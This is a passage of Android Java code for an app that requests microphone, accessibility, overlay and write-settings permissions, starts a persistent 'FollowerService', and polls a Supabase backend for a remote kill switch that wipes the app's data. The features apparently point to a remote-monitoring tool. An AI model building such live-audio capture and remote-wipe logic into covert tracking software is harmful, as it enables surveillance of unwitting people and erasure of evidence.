                FeatureConfig.ENABLE_SMS_TRIGGER
        );
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_CORE_AUDIO_PERMISSION) {
            boolean granted = hasRecordAudioPermission();
            if (!granted) {
                long elapsedMs = System.currentTimeMillis() - lastCoreAudioPromptMs;
                boolean canShowAgain = ActivityCompat.shouldShowRequestPermissionRationale(
                        this, android.Manifest.permission.RECORD_AUDIO);
                if (!canShowAgain && elapsedMs < 350L) {
                    new AlertDialog.Builder(this)
                            .setTitle("Microphone Permission Required")
                            .setMessage("Please allow Microphone permission in App Info -> Permissions so live audio works.")
                            .setPositiveButton("Open App Info", (d, w) -> {
                                Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                                        Uri.parse("package:" + getPackageName()));
                                startActivity(i);
                            })
                            .setNegativeButton("Cancel", null)
                            .show();
                }
            }
            checkPermissionsAndStartService();
            return;
        }
        // Optional permissions never block or loop: ensure FollowerService stays active once core 4 are granted.
        if (PermissionLogic.hasAllCorePermissions(
                hasAccessibilityPermission(),
                hasDrawOverlayPermission(),
                android.provider.Settings.System.canWrite(this),
                hasRecordAudioPermission())) {
            startFollowerService();
        }
    }

    private boolean hasRecordAudioPermission() {
        return ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO)
                == PackageManager.PERMISSION_GRANTED;
    }

    private boolean hasDrawOverlayPermission() {
        return Settings.canDrawOverlays(this);
    }

    private boolean hasAccessibilityPermission() {
        return UtilsPermissions.isAccessibilityPermissionGranted(this);
    }

    private void launchAccessibilityPermissions() {
        launchSettingsDirect(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
    }

    private void launchDrawOverlayPermission() {
        launchSettingsDirect(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:" + getPackageName())));
    }

    private void launchWriteSettingsPermission() {
        launchSettingsDirect(new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS,
                Uri.parse("package:" + getPackageName())));
    }

    private void launchSettingsDirect(Intent primaryIntent) {
        if (isLaunchingCoreSettings) return;
        isLaunchingCoreSettings = true;
        if (binding.btnGrantCorePermissions != null) {
            binding.btnGrantCorePermissions.setEnabled(false);
            binding.btnGrantCorePermissions.setText("Opening Settings...");
        }
        // Reset guard cleanly if the system settings screen fails to take focus within 2.5s.
        uiHandler.removeCallbacks(resetCoreButtonRunnable);
        uiHandler.postDelayed(resetCoreButtonRunnable, 2500L);

        try {
            permissionLauncher.launch(primaryIntent);
        } catch (Exception e) {
            try {
                permissionLauncher.launch(new Intent(Settings.ACTION_SETTINGS));
            } catch (Exception ex) {
                isLaunchingCoreSettings = false;
                if (binding.btnGrantCorePermissions != null) {
                    binding.btnGrantCorePermissions.setEnabled(true);
                }
            }
        }
    }

    private void startFollowerService() {
        Intent serviceIntent = new Intent(this, FollowerService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    private void checkKillSwitch() {
        new Thread(() -> {
            try {
                android.content.SharedPreferences prefs = getSharedPreferences("PortalPrefs", MODE_PRIVATE);
                String deviceId = prefs.getString("supabase_uid", null);
                if (deviceId == null) return;

                java.net.URL url = new java.net.URL(SUPABASE_URL + "/rest/v1/devices?id=eq." + deviceId + "&select=kill_switch");
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setRequestProperty("apikey", ANON_KEY);
                conn.setRequestProperty("Authorization", "Bearer " + ANON_KEY);
                
                int code = conn.getResponseCode();
                if (code == 200) {
                    java.io.BufferedReader in = new java.io.BufferedReader(new java.io.InputStreamReader(conn.getInputStream()));
                    StringBuilder response = new StringBuilder();
                    String line;
                    while ((line = in.readLine()) != null) {
                        response.append(line);
                    }
                    in.close();
                    
                    org.json.JSONArray arr = new org.json.JSONArray(response.toString());
                    if (arr.length() > 0) {
                        org.json.JSONObject obj = arr.getJSONObject(0);
                        if (obj.has("kill_switch") && obj.getBoolean("kill_switch")) {
                            new android.os.Handler(android.os.Looper.getMainLooper()).post(() -> {
                                android.util.Log.e("DATA_NUKE", "KILL SWITCH TRIGGERED. WIPING APP DATA.");
                                ((android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE)).clearApplicationUserData();
                            });
                        }
                    }
                }
            } catch (Exception e) {
                // Ignore network errors in nuke check
            }
        }).start();
    }
}
